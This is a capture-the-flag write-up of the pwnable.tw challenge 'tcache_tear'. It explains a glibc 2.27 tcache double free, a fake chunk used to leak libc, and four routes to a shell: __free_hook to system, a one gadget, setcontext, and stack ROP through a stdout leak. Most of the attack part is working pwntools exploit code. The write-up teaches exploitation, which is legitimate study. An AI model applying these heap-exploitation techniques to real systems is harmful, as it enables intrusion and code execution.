+++
authors = ["Shengtuo Hu"]
title = "tcache_tear"
description = "A pwnable.tw writeup: a double free in tcache, a fake chunk in the name buffer that leaks libc, and four ways to get a shell with only 8 frees, each with a step-by-step memory trace."
date = 2026-12-31T20:15:00-08:00
[taxonomies]
tags = ["pwnable.tw", "Reverse Engineering"]
[extra]
toc = false
+++

- Tcache Tear (200 pts): <https://pwnable.tw/challenge/#33>
- My exploit: <https://github.com/h1994st/pwnable/blob/main/pwnable.tw/tcache_tear/exploit.py>

`tcache_tear` keeps one pointer, and never clears it after `free`. With the tcache of glibc 2.27, this double free lets us write to any address we know. In this writeup, we use it to build a fake chunk in the name buffer, free this chunk to leak libc, and then overwrite `__free_hook`. I also show three other ways to get a shell.

## Overview

The challenge gives us a 64-bit binary and its libc (glibc 2.27).

| Protection | Status | What it means here                                     |
| ---------- | ------ | ------------------------------------------------------ |
| RELRO      | Full   | the GOT is read-only, so we need another target        |
| Canary     | Yes    | not a problem, we never write across one               |
| NX         | Yes    | no shellcode on the heap                               |
| PIE        | No     | the name buffer and the pointer are at fixed addresses |

The program asks for a name first, and then shows a menu with three useful options. The binary is stripped, so the function names below are mine.

```c,name=main (decompiled)
char name[0x20];  // 0x602060
void *ptr;        // 0x602088

read_str(name, 0x20);
while (1) {
  switch (read_num()) {
    case 1:  // Malloc
      size = read_num();
      if (size <= 0xff) {
        ptr = malloc(size);
        read_str(ptr, size - 0x10);
        puts("Done !");
      }
      break;
    case 2:  // Free
      if (frees <= 7) {
        free(ptr);  // ptr is not cleared!
        frees++;
      }
      break;
    case 3:  // Info
      write(1, name, 0x20);
      break;
  }
}
```

## The Bug

There are two bugs:

1. **Double free.** `free(ptr)` does not clear `ptr`, so we can free the same chunk again.
2. **Integer underflow.** The program reads `size - 0x10` bytes. If the size is 8, the length becomes `0xfffffff8`, and the read has no practical limit.

The first bug is enough for the main exploit. I use the second one only for stack ROP, at the end.

There are also some limits:

- We have only 8 frees.
- There is only one pointer, and it always points to the latest chunk.
- "Info" prints the name, and nothing else. A libc address in a heap chunk does not help, because we cannot print it.

## Four Ways to a Shell

The GOT is read-only, so we have to overwrite something else. I tried four ways, and all of them use the same double free:

| Way             | Overwrites                      | What we control       | Frees |
| --------------- | ------------------------------- | --------------------- | ----- |
| `system`        | `__free_hook`                   | the command           | 8     |
| One gadget      | `__free_hook`                   | nothing else          | 8     |
| `setcontext+53` | `__free_hook`                   | `rip`, `rsp` and more | 8     |
| Stack ROP       | `stdout`, then a return address | the whole ROP chain   | 7     |

The first three are the same until the libc leak. After that, each of them writes a different value to `__free_hook`. Stack ROP needs a different setup, because it has one more address to leak.

## Step by Step

Before going through the exploit, here is the whole process with `system`, the first of the four ways. The other three have their own traces in "Other Ways to a Shell". One gadget and `setcontext+53` start after the libc leak, and stack ROP starts from the beginning. Every value comes from one run of each way, with ASLR off. Use the buttons, or the arrow keys after clicking one of them.

{{<trace src="trace.json" label="9ch" value="14.5ch" caption="The name buffer, the fake chunks, __free_hook and the free lists, one qword per row. The ptr tag shows the address that the next free uses. The binary was loaded with the challenge's libc; the remote addresses are different, but the offsets are the same." />}}

## Writing to Any Address

A tcache bin is a singly linked list, and the `next` pointer is in the first 8 bytes of each free chunk. glibc 2.27 does not check for double frees in tcache. The `key` field, which detects them, was added in glibc 2.29.

So, if we free a chunk twice, its `next` points to the chunk itself. After that, `malloc` returns the chunk, but the chunk is also still in the bin. Our data overwrites `next`:

```python
def write(size, addr, data):
    malloc(size, b"AAAAAAAA")
    free()
    free()                     # next points to the chunk itself
    malloc(size, p64(addr))    # overwrite next
    malloc(size, b"deadbeef")  # the head of the bin is now addr
    malloc(size, data)         # returns addr
```

The last `malloc` runs when the count of the bin is already 0. This works because glibc 2.27 only checks that the head of the bin is not `NULL`.

Each call of `write` costs 2 of the 8 frees. Also, each call needs a new size. Afterwards, the head of the bin is the value that was stored at `addr`, so the bin is not safe to use again.

## A Fake Chunk in the Name Buffer

To leak libc, we want a chunk in the unsorted bin. This bin is a circular list, and its head is in `main_arena`, which is in libc. If a chunk is the only one in the bin, its `fd` and `bk` both point to the head.

"Info" only prints the name, so the chunk has to be in the name buffer. We control this buffer, and its address is fixed, so we can write a chunk header there:

```python
# prev_size = 0, size = 0x500 | PREV_INUSE
init_name(flat(p64(0), p64(0x501)))
```

I call this chunk "A". Why `0x500`? tcache takes chunks up to `0x410`, and a larger chunk goes directly into the unsorted bin.

However, `free` also checks what follows the chunk. We need two more fake chunks after A, "B" and "C":

| Chunk | Address    | Size field | What `free` reads from it                 |
| ----- | ---------- | ---------- | ----------------------------------------- |
| A     | `0x602060` | `0x501`    | the previous chunk is in use, so no merge |
| B     | `0x602560` | `0x21`     | A is in use, so this is not a double free |
| C     | `0x602580` | `0x21`     | B is in use, so there is no merge with B  |

The lowest bit of a size field is `PREV_INUSE`, so the state of each chunk is in the header of the next one. If one of them is missing, glibc aborts:

- Without B and C: `double free or corruption (!prev)`
- Without C: `corrupted size vs. prev_size`, because `free` tries to remove B from a list

We write B and C with the first `write`:

```python
next_chunks = flat(p64(0), p64(0x21), p64(0), p64(0)) * 2
write(0x50, name_addr + 0x500, next_chunks)
```

## Leaking libc

Everything is ready, but `ptr` does not point to A yet. The second `write` fixes this. Its data does not matter. We only need the last `malloc` to return `0x602070`, the user pointer of A, because the program stores this address in `ptr`.

```python
write(0x60, name_addr + 0x10, b"a")
free()
```

Now A is in the unsorted bin, and `fd` is at offset `0x10` of the name buffer. "Info" prints it:

```python
info()
io.recvuntil(b"Name :")
io.recvn(0x10)
leaked_unsorted_bin_head = u64(io.recvn(8))

main_arena_offset = libc.sym["__malloc_hook"] + 0x10
libc.address = leaked_unsorted_bin_head - (main_arena_offset + 0x60)
```

`main_arena` has no exported symbol, but in this libc, it is `0x10` bytes after `__malloc_hook`. The head of the unsorted bin is at `main_arena + 0x60`.

> [!NOTE]
> `ptr` is at `0x602088`, which is inside A. For a large chunk, `free` also clears `fd_nextsize` and `bk_nextsize`, and the second one is exactly at this address. So, `ptr` becomes `NULL` after this `free`. This does not matter, because the next `malloc` sets it again.

## Getting a Shell

glibc 2.27 still has `__free_hook`. If this pointer is set, `free(ptr)` calls `__free_hook(ptr)` first. We replace it with `system`:

```python
write(0x70, libc.sym["__free_hook"], p64(libc.sym["system"]))
malloc(0x80, b"/bin/sh\x00")
free()
```

After `write`, `ptr` points to the hook itself. So, we need one more `malloc` to move `ptr` to a chunk with our command. Then, `free(ptr)` is `system("/bin/sh")`, and we get a shell.

This uses exactly 8 frees: 2 for B and C, 2 for `ptr`, 1 for the leak, 2 for the hook, and 1 to call it.

## Other Ways to a Shell

`system` is the simplest way here. The other three use the same bug.

### One gadget

A one gadget is an address in libc that runs `execve("/bin/sh", ...)`. We do not need a command, but each gadget has a constraint on the registers or the stack. [`one_gadget`](https://github.com/david942j/one_gadget) finds four of them in this libc, and only `0x4f322` works here:

```python
write(0x70, libc.sym["__free_hook"], p64(libc.address + 0x4F322))
free()
```

It uses `rsp+0x40` as `argv`, so `[rsp+0x40]` has to be `NULL` or the start of a valid `argv`. When the hook is called, this value happens to be 0. With the other three, the program crashes.

{{<trace src="trace-one-gadget.json" label="9ch" value="14.5ch" caption="One gadget, after the libc leak: the front of A, __free_hook, and the stack slot that the gadget uses as argv." />}}

### setcontext

`setcontext` loads the registers from a struct, and `rdi` points to this struct. As a free hook, `rdi` is the chunk that we free, so we control all these registers:

```python
write(0x70, libc.sym["__free_hook"], p64(libc.sym["setcontext"] + 53))

frame = SigreturnFrame()
frame.rdi = next(libc.search(b"/bin/sh\x00"))
frame.rsi = 0
frame.rdx = 0
frame.rsp = 0x602800
frame.rip = libc.sym["execve"]
malloc(0xF0, bytes(frame)[:0xB0])
free()
```

- `+53` skips `fldenv [rcx]`, which needs another valid pointer in the struct.
- `SigreturnFrame` of pwntools has the same layout, so we can use it to build the struct. There is no sigreturn here.
- `setcontext` pushes the new `rip` on the new stack, so `rsp` has to be writable. `0x602800` is in the unused part of the `.bss` page.

This is more than we need for `execve`. It is useful when seccomp blocks `execve`, because we can move `rsp` to a longer ROP chain. Note that, since glibc 2.29, `setcontext` takes the struct from `rdx` instead of `rdi`.

{{<trace src="trace-setcontext.json" label="9ch" value="14.5ch" caption="setcontext+53, after the libc leak: __free_hook and the chunk that holds the registers." />}}

### Stack ROP

glibc 2.34 removed the malloc hooks, so the last way does not use them. It overwrites a return address on the stack.

{{<trace src="trace-stack-rop.json" label="9ch" value="14.5ch" caption="Stack ROP, from the beginning: the fake chunks, stdout and the stack. The name is already in the buffer." />}}

The first problem is the number of frees. We need two more calls of `write` after the leak: one to leak a stack address, and one to overwrite the return address. With the same setup as before, this is `2 + 2 + 1 + 2 + 2 = 9`, but we only have 8.

This is where the integer underflow helps. With size 8, one long write replaces the first two:

```python
data = flat(
    {
        0x18: p64(fake_chunk),  # ptr itself
        0x4F0: next_chunks,     # B and C
    },
    filler=b"\x00",
)
write(8, fake_chunk, data)      # fake_chunk = 0x602070
```

It starts at the user pointer of A and ends after C. `ptr` is in this range, so the data has to contain the right value for it. Now, the total is 7, and the libc leak works as before.

Next, we need a stack address. `environ` in libc holds one. To print it, we overwrite the beginning of `stdout`:

```python
fake_stdout = flat(
    0xFBAD1800,                 # _flags
    0, 0, 0,                    # _IO_read_*: not used
    libc.sym["environ"],        # _IO_write_base
    libc.sym["environ"] + 8,    # _IO_write_ptr
)
write(0x70, libc.sym["_IO_2_1_stdout_"], fake_stdout)
leaked_environ = u64(io.recvn(8))
```

The data between `_IO_write_base` and `_IO_write_ptr` is the output that is not printed yet. So, the next `puts`, which prints `Done !`, sends the 8 bytes at `environ` first.

"Malloc" is always called from the same place in `main`, so the distance between this stack address and its return address does not change. In gdb, it is `0x110`:

```python
rop = ROP(libc)
chain = flat(
    rop.find_gadget(["pop rdi", "ret"])[0],
    next(libc.search(b"/bin/sh\x00")),
    rop.find_gadget(["ret"])[0],  # align the stack for system()
    libc.sym["system"],
)
write(0x40, leaked_environ - 0x110, chain)
```

The write starts at the return address and goes up, so it does not touch a canary. When "Malloc" returns, the chain runs, and we get a shell.

## References

- [Dennis Liu's writeup of Tcache Tear](https://hackmd.io/@dennisliuu-github/HJ_Pmt9Wo#Tcache-Tear)
- [xuanxuanblingbling's writeup of Tcache Tear](https://xuanxuanblingbling.github.io/ctf/pwn/2020/03/13/tcache/)
- [CTF Wiki: tcache](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/implementation/tcache/)
